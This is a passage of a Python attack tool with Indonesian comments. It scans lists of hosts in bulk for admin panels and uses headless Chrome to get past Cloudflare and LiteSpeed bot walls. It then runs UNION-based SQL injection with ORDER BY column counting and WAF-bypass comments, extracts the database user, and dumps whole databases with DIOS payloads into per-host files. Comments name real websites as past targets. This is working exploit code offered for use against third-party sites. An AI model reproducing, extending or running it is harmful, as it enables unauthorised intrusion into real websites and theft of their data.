    while marker < 99999:
        if all(str(marker + i) not in orig_nums and str(marker + i) not in orig_raw
               for i in range(col_count)):
            return marker
        marker += 100
    return None


def find_displayed_columns(inj, col_count, orig_nums, quote_ctx="%27",
                           bypass=False, orig_raw=""):
    marker = pick_unique_marker(orig_nums, col_count, orig_raw)
    if marker is None:
        return [], None
    markers = [marker + i for i in range(col_count)]

    def _build(cols):
        if bypass:
            suffix = f"-{inj.value}{quote_ctx}+/*!12345union*/+select+{cols}--+"
        else:
            suffix = f"-{inj.value}{quote_ctx}+union+select+{cols}--+"
        return inj.url(suffix)

    cols = ",".join(str(m) for m in markers)
    test_url = _build(cols)
    r = fetch(test_url)
    if r is not None and r.status_code == 200:
        nums = get_visible_numbers(r.text)
        displayed = [i for i, m in enumerate(markers, start=1) if str(m) in nums]
        if displayed:
            return displayed, test_url

    displayed = []
    for i in range(col_count):
        cols_list = ["NULL"] * col_count
        cols_list[i] = str(markers[i])
        cols = ",".join(cols_list)
        test_url = _build(cols)
        r = fetch(test_url)
        if r is None or r.status_code != 200:
            continue
        nums = get_visible_numbers(r.text)
        if str(markers[i]) in nums:
            displayed.append(i + 1)

    return displayed, test_url


def build_union_url(inj, col_count, displayed, payload, mode, quote_ctx="%27"):
    first_col = min(displayed)
    cols_list = []
    for i in range(1, col_count + 1):
        if i == first_col:
            cols_list.append(payload)
        else:
            cols_list.append("NULL")
    cols = ",".join(cols_list)
    if mode == "plain":
        suffix = f"-{inj.value}{quote_ctx}+union+select+{cols}--+"
    else:
        suffix = f"-{inj.value}{quote_ctx}+/*!12345union*/+select+{cols}--+"
    return inj.url(suffix)


def try_dios(inj, col_count, displayed, mode, orig_text, quote_ctx="%27"):
    for idx, raw in enumerate(DIOS_PAYLOADS, 1):
        payload = encode_payload(raw)
        url = build_union_url(inj, col_count, displayed, payload, mode, quote_ctx)
        r = fetch(url)
        if r is None or r.status_code != 200:
            time.sleep(random.uniform(0.2, 0.4))
            continue
        vis = visible_text(r.text)
        if DIOS_SENTINEL not in vis:
            time.sleep(random.uniform(0.2, 0.4))
            continue
        if any(e.lower() in r.text.lower() for e in SQL_ERRORS):
            time.sleep(random.uniform(0.2, 0.4))
            continue
        if not has_table_column(vis):
            time.sleep(random.uniform(0.2, 0.4))
            continue
        data = extract_data_from_html(r.text).replace(DIOS_SENTINEL, "").strip()
        return True, idx, url, data
    return False, 0, None, ""


# ============================================================
# SQLI — satu percobaan (konteks)
# ============================================================
WALL_MARKER_RE = re.compile(
    r"(one moment, please|just a moment|wssplashchk|wsidchk|checking your browser"
    r"|verify you are human|please wait while your request)", re.I)


def is_wall_page(text):
    """Interstitial JS-wall (LiteSpeed wssplashchk / CF) — bukan konten asli."""
    return bool(text) and len(text) < 60000 and bool(WALL_MARKER_RE.search(text[:4000]))


def find_col_count_union(inj, quote_ctx, orig_text, orig_nums=None):
    """Fallback hitung kolom lewat enumerasi UNION (tanpa ORDER BY).

    Bug lama: column count HANYA lewat `ORDER BY n` + deteksi perubahan
    halaman. Pada target seperti bloggertravelista.com, `-3` (no rows) sudah
    mengubah halaman baseline pada order by 1, dan SEMUA n berikutnya
    menghasilkan halaman kosong identik -> col_count=0 -> SQLi dianggap gagal,
    padahal UNION 16 kolom terbukti jalan (lihat CONTOH/vuln).
    Solusi: naikkan jumlah kolom 1..50 dengan `UNION SELECT <marker unik>`.
    Marker HARUS angka yang tidak ada di halaman asli (mis. 71111..71160),
    karena cek "angka 1 ada di halaman" selalu benar dan menghasilkan n=1 palsu.
    Return (col_count, url) atau (None, None).
    """
    # marker unik: pastikan tidak muncul di teks asli
    raw = orig_text or ""
    base_marker = 71111
    while str(base_marker) in raw and base_marker < 99000:
        base_marker += 100
    empty_len = -1
    r0 = fetch(inj.url(f"-{inj.value}{quote_ctx}--+"))
    if r0 is not None:
        empty_len = len(r0.text)
    for n in range(1, 51):
        markers = [base_marker + i for i in range(n)]
        cols = ",".join(str(m) for m in markers)
        suffix = f"-{inj.value}{quote_ctx}+union+select+{cols}--+"
        u = inj.url(suffix)
        r = fetch(u)
        if r is None:
            continue
        if is_blocked(r):
            return None, None
        if r.status_code != 200:
            continue
        nums = get_visible_numbers(r.text)
        hit = [m for m in markers if str(m) in nums]
        if hit:
            # query valid DAN kolomnya benar-benar dirender
            return n, u
        time.sleep(random.uniform(0.05, 0.15))
    return None, None


def find_chrome_binary():
    """Cari executable Chrome/Chromium (Windows, Linux, cache Playwright)."""
    import shutil
    cands = [os.environ.get("CHROME_BIN"), os.environ.get("CHROMIUM_BIN"),
             shutil.which("google-chrome"), shutil.which("google-chrome-stable"),
             shutil.which("chromium"), shutil.which("chromium-browser"),
             shutil.which("chrome")]
    for pat in ("~/.cache/ms-playwright/chromium-*/chrome-linux*/chrome",
                "/mnt/c/Program Files/Google/Chrome/Application/chrome.exe",
                "/mnt/c/Program Files (x86)/Google/Chrome/Application/chrome.exe",
                "C:/Program Files/Google/Chrome/Application/chrome.exe",
                "C:/Program Files (x86)/Google/Chrome/Application/chrome.exe"):
        cands += [p for p in __import__("glob").glob(os.path.expanduser(pat))]
    for c in cands:
        if c and os.path.exists(c):
            return c
    return None


def browser_clear_wall(base_url, timeout=30):
    """Lewati JS-wall (wssplashchk / Cloudflare) via Chrome headless, lalu panen
    cookie sesi supaya semua request `requests` berikutnya bersih.

    FIX #2: tanpa ini, SEMUA path menjawab interstitial yang sama -> dianggap
    wildcard -> "tidak ada panel admin" -> SQLi tidak pernah dijalankan
    (kasus samkong.ac.th/backend/ dan marinejob.net/admin/).
    Return dict {name: value} atau None.
    """
    try:
        from selenium import webdriver
        from selenium.webdriver.chrome.options import Options
    except ImportError:
        return None
    o = Options()
    o.add_argument("--headless=new")
    o.add_argument("--no-sandbox")
    o.add_argument("--disable-dev-shm-usage")
    o.add_argument("--disable-gpu")
    o.add_argument("--disable-blink-features=AutomationControlled")
    o.add_argument(f"--user-agent={DEFAULT_UA}")
    o.add_argument("--log-level=3")
    o.add_argument("--window-size=1280,900")
    try:
        o.add_experimental_option("excludeSwitches", ["enable-logging"])
        o.add_experimental_option("useAutomationExtension", False)
    except Exception:
        pass
    binp = find_chrome_binary()
    if binp:
        o.binary_location = binp
    try:
        d = webdriver.Chrome(options=o)
    except Exception as e:
        log("!", f"browser fallback tidak tersedia: {str(e)[:80]}", "yellow")
        return None
    try:
        d.set_page_load_timeout(45)
        d.get(base_url)
        t0 = time.time()
        cleared = False
        while time.time() - t0 < timeout:
            try:
                src = d.page_source or ""
            except Exception:
                src = ""
            if src.strip() and not is_wall_page(src):
                cleared = True
                break
            time.sleep(1.5)
        if not cleared:
            return None
        time.sleep(1.0)          # beri waktu redirect paska-wall
        return {c["name"]: c["value"] for c in d.get_cookies()}
    except Exception as e:
        log("!", f"browser fallback error: {str(e)[:80]}", "yellow")
        return None
    finally:
        try:
            d.quit()
        except Exception:
            pass


class _MockResp:
    """Pembungkus hasil browser supaya looks_like_panel() bisa dipakai ulang."""
    def __init__(self, text, status_code=200, headers=None):
        self.text = text
        self.status_code = status_code
        self.headers = headers or {}


def browser_verify_panels(urls, baseline=None, timeout=30):
    """Buka path yang kena JS-wall di Chrome, tunggu wall selesai, nilai panel.

    FIX #2: `requests` tidak bisa melewati wssplashchk/CF, jadi path admin yang
    terlindungi wall tidak pernah bisa dinilai. Satu sesi browser dipakai untuk
    semua URL; setelah wall selesai, HTML asli dinilai dengan looks_like_panel()
    yang sama supaya kriteria tetap konsisten.
    Return list (url, status, reason).
    """
    try:
        from selenium import webdriver
        from selenium.webdriver.chrome.options import Options
    except ImportError:
        return []
    o = Options()
    for a in ("--headless=new", "--no-sandbox", "--disable-dev-shm-usage",
              "--disable-gpu", "--disable-blink-features=AutomationControlled",
              f"--user-agent={DEFAULT_UA}", "--log-level=3", "--window-size=1280,900"):
        o.add_argument(a)
    try:
        o.add_experimental_option("excludeSwitches", ["enable-logging"])
    except Exception:
        pass
    binp = find_chrome_binary()
    if binp:
        o.binary_location = binp
    try:
        d = webdriver.Chrome(options=o)
    except Exception as e:
        log("!", f"browser panel-check gagal start: {str(e)[:70]}", "yellow")
        return []
    found = []
    try:
        d.set_page_load_timeout(45)
        for u in urls:
            try:
                d.get(u)
                t0 = time.time()
                src = ""
                while time.time() - t0 < timeout:
                    try:
                        src = d.page_source or ""
                    except Exception:
                        src = ""
                    if src.strip() and not is_wall_page(src):
                        break
                    time.sleep(1.5)
                if not src.strip() or is_wall_page(src):
                    log("DBG", f"wall tidak selesai: {u}", "white")
                    continue
                ok, reason = looks_like_panel(_MockResp(src, 200), baseline)
                if ok:
                    found.append((u, 200, f"browser:{reason}"))
                    log("FOUND", f"Admin panel (via browser): {u} (200, {reason})", "green")
                else:
                    log("DBG", f"bukan panel: {u} (title={get_title(src)[:40]!r})", "white")
            except Exception as e:
                log("DBG", f"error {u}: {str(e)[:60]}", "white")
                continue
    finally:
        # FIX #2c: panen cookie dari sesi browser yang sudah melewati wall —
        # tahap SQLi (find_parameters/fetch) memakai requests, dan tanpa cookie
        # ini crawl akan menerima interstitial lagi.
        try:
            wc = getattr(_tls, "wall_cookies", None) or {}
            for c in d.get_cookies():
                wc[c["name"]] = c["value"]
            _tls.wall_cookies = wc
        except Exception:
            pass
        try:
            d.quit()
        except Exception:
            pass
    return found


def browser_fetch_html(url, timeout=25):
    """Ambil HTML final sebuah URL lewat browser (melewati JS-wall), sekalian
    panen cookie wall ke _tls (FIX #2d — fallback crawl saat requests kena wall).
    Return html string atau None."""
    try:
        from selenium import webdriver
        from selenium.webdriver.chrome.options import Options
    except ImportError:
        return None
    o = Options()
    for a in ("--headless=new", "--no-sandbox", "--disable-dev-shm-usage",
              "--disable-gpu", "--disable-blink-features=AutomationControlled",
              f"--user-agent={DEFAULT_UA}", "--log-level=3", "--window-size=1280,900"):
        o.add_argument(a)
    try:
        o.add_experimental_option("excludeSwitches", ["enable-logging"])
    except Exception:
        pass
    binp = find_chrome_binary()
    if binp:
        o.binary_location = binp
    try:
        d = webdriver.Chrome(options=o)
    except Exception as e:
        log("!", f"browser fetch gagal start: {str(e)[:70]}", "yellow")
        return None
    try:
        d.set_page_load_timeout(45)
        d.get(url)
        t0 = time.time()
        src = ""
        while time.time() - t0 < timeout:
            try:
                src = d.page_source or ""
            except Exception:
                src = ""
            if src.strip() and not is_wall_page(src):
                break
            time.sleep(1.5)
        if not src.strip() or is_wall_page(src):
            return None
        try:
            wc = getattr(_tls, "wall_cookies", None) or {}
            for c in d.get_cookies():
                wc[c["name"]] = c["value"]
            _tls.wall_cookies = wc
        except Exception:
            pass
        return src
    except Exception as e:
        log("!", f"browser fetch error: {str(e)[:70]}", "yellow")
        return None
    finally:
        try:
            d.quit()
        except Exception:
            pass


def maybe_clear_wall(resolved):
    """Jika homepage di belakang JS-wall, panen cookie dan simpan per-thread."""
    try:
        s = make_session()
        try:
            r = s.get(resolved.rstrip("/") + "/", timeout=REQUEST_TIMEOUT,
                      allow_redirects=True)
            walled = is_wall_page(r.text)
        finally:
            s.close()
    except requests.RequestException:
        return False
    if not walled:
        return False
    log("!", "JS-wall terdeteksi (wssplashchk/CF) — mencoba lewat via browser", "yellow")
    cookies = browser_clear_wall(resolved.rstrip("/") + "/")
    if not cookies:
        log("×", "wall tidak bisa dilewati (browser gagal / challenge berat)", "red")
        return False
    _tls.wall_cookies = cookies
    log("INFO", f"wall dilewati, {len(cookies)} cookie dipanen", "green")
    return True


def _scan_context(inj, quote_ctx, baseline):
    """Return dict VULN atau None. Tidak menulis file."""
    orig = baseline["resp"]
    orig_nums = baseline["nums"]

    if quote_ctx:
        st = Status(f"test error-based ({inj.key}={inj.value}{quote_ctx})...")
        step1_url = inj.url(f"{inj.value}{quote_ctx}")
        r1 = fetch(step1_url)
        if r1 is None:
            st.fail("request gagal (no response)")
            return None
        if is_blocked(r1):
            st.fail(f"kemungkinan WAF/blokir (HTTP {r1.status_code})")
            return None
        # FIX #4: jangan menyerah kalau quote tidak mengubah halaman. Banyak
        # site menekan SQL error (display_errors=off) sehingga `id=6'` tampak
        # sama dengan `id=6`, padahal UNION tetap jalan (lihat samkong.ac.th).
        if not baseline_changed(baseline, r1):
            st.ok("(tidak ada perubahan — error suppressed, lanjut ke kolom)")
        else:
            st.ok()
        time.sleep(random.uniform(0.1, 0.25))
    else:
        st = Status(f"test numerik ({inj.key}={inj.value})...")
        st.ok("(skip step-1, col_count = deteksi)")
        time.sleep(random.uniform(0.1, 0.25))

    st = Status("test column count...")
    col_count = None
    blocked_streak = 0
    for n in range(1, 51):
        st.tick()
        ob_url = inj.url(f"{inj.value}{quote_ctx}+order+by+{n}--+")
        r = None
        for _attempt in range(3):
            r = fetch(ob_url)
            if r is not None:
                break
            time.sleep(random.uniform(0.3, 0.6))
        if r is None:
            st.fail(f"request gagal berulang (order by {n})")
            return None
        time.sleep(random.uniform(0.1, 0.2))
        if is_blocked(r):
            blocked_streak += 1
            if blocked_streak >= 5:
                st.fail(f"target memblokir (HTTP {r.status_code}) pada order by {n}")
                return None
            continue
        blocked_streak = 0
        if baseline_changed(baseline, r):
            col_count = n - 1
            break

    if not col_count or col_count < 1:
        # FIX #1: ORDER BY tidak konklusif (mis. `-3` sudah mengosongkan halaman
        # sehingga semua ORDER BY n tampak 'berubah' pada n=1). Coba enumerasi UNION.
        st.fail("ORDER BY tidak konklusif, coba enumerasi UNION")
        col_count, _ = find_col_count_union(inj, quote_ctx, orig.text)
    if not col_count or col_count < 1:
        st.fail("tidak dapat menentukan kolom (limit 50, ORDER BY+UNION)")
        return None
    st.ok(f"kolom = {col_count}")
    time.sleep(random.uniform(0.1, 0.25))

    st = Status("cari kolom tampil...")
    displayed, _ = find_displayed_columns(inj, col_count, orig_nums,
                                          quote_ctx=quote_ctx,
                                          bypass=False, orig_raw=orig.text)
    mode = "plain"
    if not displayed:
        displayed, _ = find_displayed_columns(inj, col_count, orig_nums,
                                              quote_ctx=quote_ctx,
                                              bypass=True, orig_raw=orig.text)
        mode = "bypass"
    if not displayed:
        st.fail("kolom tampil tidak ditemukan")
        return None
    st.ok(f"kolom tampil = {displayed} ({mode})")
    time.sleep(random.uniform(0.1, 0.25))

    st = Status("verifikasi SQLi...")
    user_col = max(displayed)
    cols_list = ["NULL"] * col_count
    cols_list[user_col - 1] = "concat(0x7e,user(),0x7e)"
    user_cols = ",".join(cols_list)

    if mode == "plain":
        suffix = f"-{inj.value}{quote_ctx}+union+select+{user_cols}--+"
    else:
        suffix = f"-{inj.value}{quote_ctx}+/*!12345union*/+select+{user_cols}--+"
    user_url = inj.url(suffix)

    r_user = fetch(user_url)
    if r_user is None or r_user.status_code != 200:
        st.fail(f"no response (HTTP {r_user.status_code if r_user else 'none'})")
        return None

    m_user = USER_SENTINEL_RE.search(visible_text(r_user.text))
    if not m_user:
        st.fail("user() tidak terlihat (sentinel tidak ada)")
        return None
    db_user = m_user.group(1)
    st.ok(Fore.GREEN + Style.BRIGHT + f"VULN — {db_user}")

    out("")
    out(f"  {Fore.GREEN}{Style.BRIGHT}  ██████  VULNERABLE  ██████{Style.RESET_ALL}")
    out(f"  {Fore.GREEN}  DB User : {Style.BRIGHT}{db_user}{Style.RESET_ALL}")
    out(f"  {Fore.GREEN}  URL     : {Fore.WHITE}{user_url}{Style.RESET_ALL}")
    out("")

    st = Status("dump database (DIOS)...")
    ok, idx, dios_url, dios_data = try_dios(inj, col_count, displayed, mode,
                                            orig.text, quote_ctx)
    if ok:
        st.ok(f"payload #{idx}")
    else:
        st.fail("DIOS gagal")

    return {
        "db_user": db_user,
        "user_url": user_url,
        "ctx": "string" if quote_ctx else "numeric",
        "dios_ok": ok,
        "dios_idx": idx,
        "dios_url": dios_url,
        "dios_data": dios_data,
    }


def scan_url(url):
    """Coba semua param × konteks. Return dict VULN atau None."""
    parsed = urlparse(url)
    params = parse_qs(parsed.query, keep_blank_values=True)

    numeric = find_numeric_params(params)
    if not numeric:
        out(f"  {Fore.RED}[✗]{Style.RESET_ALL} tidak ada parameter numerik")
        return None

    reset_session()
    baseline = build_baseline(url)
    if baseline is None:
        out(f"  {Fore.RED}[✗]{Style.RESET_ALL} gagal akses target")
        return None

    keys = [k for k, _, _ in numeric]
    out(f"  {Fore.GREEN}[✓]{Style.RESET_ALL} {len(numeric)} param numerik: "
        f"{Fore.CYAN}{keys}{Style.RESET_ALL}")

    for key, value, idx in numeric:
        inj = Injection(parsed, params, key, value, idx)
        dup = f"[{idx}]" if len(params.get(key, [])) > 1 else ""
        out(f"  {Fore.CYAN}[*]{Style.RESET_ALL} uji {key}={value}{dup} @ {inj.base}")
        for ctx, label in (("%27", "string '"), ("", "numeric")):
            out(f"  {Fore.CYAN}[*]{Style.RESET_ALL}   konteks {label}")
            v = _scan_context(inj, ctx, baseline)
            if v:
                return v
    return None


# ============================================================
# ORKESTRASI PER HOST
# ============================================================
def process_host(host, port, admin_paths, path_threads, rate):
    """Jalankan admin_finder lalu sqli untuk satu host. Return dict hasil."""
    label = _netloc(host, port)
    _tls.tag = f"[{label}] "

    result = {
        "label": label,
        "sanitized": sanitize_name(label),
        "admin_results": [],
        "admin_stats": None,
        "admin_baseline": None,
        "vuln": None,
        "status": "skip",
        "error": None,
    }

    resolved = resolve_base(label)
    if not resolved:
        log("×", "tidak bisa diakses (https/http, www/non-www)", "red")
        result["status"] = "unreachable"       # FIX #2e: jangan dicampur "Dilewati"
        return result

    scheme = urlparse(resolved).scheme
    log("INFO", f"resolved: {resolved}", "cyan")

    # FIX #2: lewati JS-wall SEBELUM scan, supaya baseline dan semua path
    # dibaca dari konten asli, bukan interstitial yang identik untuk semua URL.
    _tls.wall_cookies = None
    try:
        maybe_clear_wall(resolved)
    except Exception as e:
        log("!", f"wall-check error: {e}", "yellow")

    limiter = RateLimiter(rate)
    _tls.limiter = limiter

    try:
        _, admin_results, admin_stats, admin_baseline = scan_target(
            host, port, scheme, admin_paths, path_threads, limiter)
    except Exception as e:
        result["error"] = str(e)
        log("×", f"admin_finder error: {e}", "red")
        return result

    result["admin_results"] = admin_results
    result["admin_stats"] = admin_stats
    result["admin_baseline"] = admin_baseline

    # FIX #2: path yang kena JS-wall belum bisa dinilai oleh requests. Verifikasi
    # lewat browser SEBELUM menyimpulkan "tidak ada panel admin".
    wall_urls = (admin_stats or {}).get("wall_urls") or []
    if wall_urls:
        log("INFO", f"{len(wall_urls)} path di balik JS-wall, verifikasi via browser", "yellow")
        try:
            extra = browser_verify_panels(sorted(set(wall_urls))[:15], admin_baseline)
        except Exception as e:
            extra = []
            log("!", f"browser panel-check error: {e}", "yellow")
        if extra:
            seen_u = {u for u, _, _ in admin_results}
            for item in extra:
                if item[0] not in seen_u:
                    admin_results.append(item)
                    seen_u.add(item[0])
            result["admin_results"] = admin_results

    if not admin_results:
        # FIX #2e: bedakan "host tidak terjangkau" (drop koneksi) dari
        # "tidak ada panel" supaya ringkasan tidak menyembunyikan sebab.
        st = admin_stats or {}
        if st.get("total", 0) == 0 or st.get("errors", 0) >= st.get("total", 0):
            result["status"] = "unreachable"
            log("!", "host tidak terjangkau / men-drop koneksi (unreachable)", "red")
        else:
            log("INFO", "tidak ada panel admin", "yellow")
        return result

    log("INFO", f"{len(admin_results)} panel admin ditemukan, lanjut sqli", "green")

    # FIX #2e: scan path yang burst sering memicu rate-limit wall. Beri jeda
    # pendinginan sebelum crawl parameter, dan segarkan cookie wall kalau perlu.
    if wall_urls:
        time.sleep(random.uniform(4.0, 7.0))
        try:
            ck = browser_clear_wall(resolved.rstrip("/") + "/")
            if ck:
                wc = getattr(_tls, "wall_cookies", None) or {}
                wc.update(ck)
                _tls.wall_cookies = wc
        except Exception:
            pass

    st = Status("mencari parameter (sqli)...")
    targets = find_parameters(resolved, max_params=10)
    if not targets:
        st.fail("tidak ada parameter numerik")
        result["status"] = "admin_only"
        return result
    st.ok(f"{len(targets)} parameter")
    out("")

    for i, target_url in enumerate(targets, 1):
        out(f"  {Fore.CYAN}>>> [{i}/{len(targets)}] {Style.RESET_ALL}{target_url}")
        v = scan_url(target_url)
        if v:
            result["vuln"] = v
            result["status"] = "vuln"
            return result

    result["status"] = "admin_only"
    return result


def write_host_file(result):
    """Tulis {sanitized}.txt: VULN + DIOS (jika ada) + maks 10 URL admin."""
    vuln = result["vuln"]
    admin_results = result["admin_results"]
    path = f"{result['sanitized']}.txt"

    top = sorted({u for u, _, _ in admin_results})[:MAX_URLS_HOSTFILE]

    with open(path, "w", encoding="utf-8") as f:
        f.write(f"VULN => {vuln['db_user']}\n")
        f.write(f"URL  : {vuln['user_url']}\n")
        f.write(f"CTX  : {vuln['ctx']}\n\n")

        if vuln["dios_ok"]:
            f.write(f"=== DIOS DUMP (payload #{vuln['dios_idx']}) ===\n")
            f.write(f"URL: {vuln['dios_url']}\n\n")
            f.write("=== ADMIN LOGIN ===\n")
            for u in top:
                f.write(f"{u}\n")
            f.write("\n")
            f.write(vuln["dios_data"] + "\n")
            f.write("=== END ===\n")
        else:
            f.write("=== ADMIN LOGIN ===\n")
            for u in top:
                f.write(f"{u}\n")

    log("INFO", f"saved: {path}", "green")


def write_admfind_block(f, lock, result):
    """Tulis blok host ke results_admin_finder.txt (maks 20 URL)."""
    stats = result["admin_stats"]
    baseline = result["admin_baseline"]
    admin_results = result["admin_results"]
    if stats is None:
        return

    _, ratio = classify_target(admin_results, stats, baseline)
    diag = (f"#   total={stats['total']} wildcard={stats['wildcard']} "
            f"redirect_root={stats['redirect_root']} weak={stats['weak']} "
            f"errors={stats['errors']} dominant={ratio:.0%}")

    top = sorted({u for u, _, _ in admin_results})[:MAX_URLS_ADMFILE]

    with lock:
        f.write(diag + "\n")
        for u in top:
            f.write(f"{u}\n")
        f.write("\n")
        f.flush()


def build_parser():
    parser = argparse.ArgumentParser(
        description="SQLI + ADMFIND — discovery panel admin lalu uji UNION per host",
        epilog=(
            "Contoh:\n"
            "  python admin_finder_sqli.py\n"
            "  python admin_finder_sqli.py --list list.txt --hosts 5 --path-threads 5 --rate 5\n"
            "\n"
            "Format list.txt: satu host per baris (tanpa http:// atau https://).\n"
            "  example.com\n"
            "  example.com:8010\n"
            "  # baris komentar diabaikan\n"
            "\n"
            "Alur per host: resolve -> admin_finder (445 path) -> sqli (crawl + UNION).\n"
            "Kalau tidak ada panel admin, sqli tidak dijalankan.\n"
            "Kalau panel ada tapi tidak ada param numerik atau tidak VULN,\n"
            "hasil masuk results_admin_finder.txt saja.\n"
            "Kalau VULN, hasil masuk {host}.txt + results_admin_finder.txt."
        ),
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    parser.add_argument("--list", "-l", default="list.txt", metavar="FILE",
                        dest="target_list",
                        help="File daftar host (default: list.txt)")
    parser.add_argument("--hosts", "-H", type=int, default=DEFAULT_HOSTS,
                        help=f"Jumlah host paralel (default {DEFAULT_HOSTS})")
    parser.add_argument("--path-threads", "-pt", type=int, default=DEFAULT_PATH_THREADS,
                        help=f"Worker wordlist per host (default {DEFAULT_PATH_THREADS})")
    parser.add_argument("--rate", "-r", type=float, default=DEFAULT_RATE,
                        help=f"Batas req/detik per host (default {DEFAULT_RATE}; 0 = tanpa batas)")
    parser.add_argument("--paths", "-p", default="wordlist/admin_paths.txt",
                        help="File wordlist path admin")
    parser.add_argument("--check-updates", "-cu", action="store_true",
                        help="Cek versi upstream lalu keluar")
    parser.add_argument("--verbose", "-v", action="store_true",
                        help="Tampilkan setiap URL yang diuji admin_finder")
    return parser


def main(argv=None):
    args = build_parser().parse_args(argv)

    global VERBOSE
    VERBOSE = args.verbose

    if args.check_updates:
        check_for_updates()
        return 0

    if not (MIN_THREADS <= args.hosts <= MAX_THREADS):
        log("×", f"--hosts harus antara {MIN_THREADS} dan {MAX_THREADS} "
                f"(Anda memasukkan: {args.hosts}).", "red")
        return 2
    if not (MIN_THREADS <= args.path_threads <= MAX_THREADS):
        log("×", f"--path-threads harus antara {MIN_THREADS} dan {MAX_THREADS} "
                f"(Anda memasukkan: {args.path_threads}).", "red")
        return 2
    if args.hosts > WARN_THREADS:
        log("!", f"--hosts {args.hosts} > {WARN_THREADS}: kemungkinan memicu WAF.", "yellow")
    if args.path_threads > WARN_THREADS:
        log("!", f"--path-threads {args.path_threads} > {WARN_THREADS}: "
                f"kemungkinan CPU-bound.", "yellow")
    if args.rate < 0:
        log("×", f"--rate tidak boleh negatif (Anda memasukkan: {args.rate}).", "red")
        return 2

    signal.signal(signal.SIGINT, handle_interrupt)
    print_banner()

    try:
        targets, invalid = collect_targets([], args.target_list)
    except (FileNotFoundError, ValueError) as e:
        log("×", str(e), "red")
        return 1

    for raw, src in invalid:
        log("×", f"Entri dilewati ({src}): {raw!r} — format tidak valid.", "red")
    if invalid:
        log("INFO", f"{len(invalid)} entri dilewati, {len(targets)} target akan discan.", "yellow")

    if not targets:
        log("×", "Tidak ada target valid.", "red")
        return 1

    try:
        admin_paths = load_admin_paths(args.paths)
    except (FileNotFoundError, ValueError) as e:
        log("×", str(e), "red")
        return 1

    check_internet_connection()

    Status.PARALLEL = True
    admfind_path = "results_admin_finder.txt"
    admfind_lock = Lock()

    vuln_hosts = []
    admin_only_hosts = []
    unreachable_hosts = []
    skipped = 0

    log("INFO", f"{len(targets)} host akan diproses "
                f"(hosts={args.hosts}, path-threads={args.path_threads}, "
                f"rate={args.rate}/host)", "cyan")
    out("")

    try:
        with open(admfind_path, "w", encoding="utf-8") as admfind_f:
            admfind_f.write(f"# SQLI + ADMFIND v{PROBER_VERSION}\n")
            admfind_f.write(f"# waktu   : {time.strftime('%Y-%m-%d %H:%M:%S')}\n")
            admfind_f.write(f"# hosts   : {args.hosts}\n")
            admfind_f.write(f"# paths   : {args.paths} ({len(admin_paths)} path)\n")
            admfind_f.write(f"# rate    : {args.rate} req/s per-host\n")
            admfind_f.write(f"# target  : {len(targets)}\n\n")
            admfind_f.flush()

            with ThreadPoolExecutor(max_workers=args.hosts) as ex:
                futures = {ex.submit(process_host, h, p, admin_paths,
                                     args.path_threads, args.rate): (h, p)
                           for h, p in targets}
                for fut in as_completed(futures):
                    r = fut.result()
                    if r.get("error"):
                        skipped += 1
                        continue
                    if r["status"] == "vuln":
                        vuln_hosts.append(r["label"])
                        write_host_file(r)
                        write_admfind_block(admfind_f, admfind_lock, r)
                    elif r["status"] == "admin_only":
                        admin_only_hosts.append(r["label"])
                        write_admfind_block(admfind_f, admfind_lock, r)
                    elif r["status"] == "unreachable":
                        unreachable_hosts.append(r["label"])
                    else:
                        skipped += 1
    except KeyboardInterrupt:
        _tls.tag = ""
        log("!", "Dihentikan user (worker aktif akan selesai lebih dulu).", "yellow")

    _tls.tag = ""
    out("")
    log("INFO", "Ringkasan:", "cyan")
    print(colored(f"  VULN + panel : {len(vuln_hosts)}", "green"))
    for h in vuln_hosts:
        print(colored(f"    - {h} (file: {sanitize_name(h)}.txt)", "green"))
    print(colored(f"  Panel saja   : {len(admin_only_hosts)}", "yellow"))
    for h in admin_only_hosts:
        print(colored(f"    - {h}", "yellow"))
    if unreachable_hosts:
        print(colored(f"  Tidak terjangkau : {len(unreachable_hosts)}", "red"))
        for h in unreachable_hosts:
            print(colored(f"    - {h} (drop koneksi / WAF berat — coba lagi nanti)", "red"))
    print(colored(f"  Dilewati     : {skipped}", "red"))
    log("INFO", f"Admin results: {admfind_path}", "cyan")
    log("INFO", "Scanning complete.", "cyan")
    return 0


if __name__ == "__main__":
    sys.exit(main())